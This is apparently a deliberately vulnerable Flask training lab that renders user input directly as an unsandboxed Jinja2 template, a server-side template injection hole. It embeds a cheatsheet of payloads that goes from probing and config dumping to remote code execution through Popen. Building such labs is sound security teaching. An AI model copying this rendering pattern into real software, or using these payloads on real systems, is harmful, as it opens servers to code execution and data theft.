from flask import Flask, request
from markupsafe import escape
from jinja2 import Environment

app = Flask(__name__)

TITLE = "SSTI Lab — Jinja2 (Python / Flask)"
PROBE = "{{7*7}}"
CHEATSHEET = (
    "Probe:         {{7*7}}  -> 49\n"
    "Config dump:   {{config}}\n"
    "Class chain:   {{''.__class__.__mro__}}\n"
    "Subclasses:    {{''.__class__.__mro__[1].__subclasses__()}}\n"
    "RCE (adjust index to find Popen):\n"
    "  {{''.__class__.__mro__[1].__subclasses__()[N](\n"
    "    ['id'],stdout=-1).communicate()}}"
)

PAGE = """\
<!DOCTYPE html>
<html><head><title>{title}</title></head><body>
<h1>{title}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">{payload}</textarea><br><br>
  <input type="submit" value="Render">
</form>
{result_block}
<hr><h2>Cheatsheet</h2><pre>{cheatsheet}</pre>
</body></html>"""


@app.route("/", methods=["GET", "POST"])
def index():
    result_block = ""
    payload = PROBE
    if request.method == "POST":
        payload = request.form.get("payload", "")
        try:
            result = Environment().from_string(payload).render()
            result_block = f"<h2>Result</h2><pre>{escape(result)}</pre>"
        except Exception as e:
            result_block = f"<h2>Error</h2><pre>{escape(str(e))}</pre>"
    return PAGE.format(
        title=TITLE,
        payload=escape(payload),
        result_block=result_block,
        cheatsheet=escape(CHEATSHEET),
    )


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
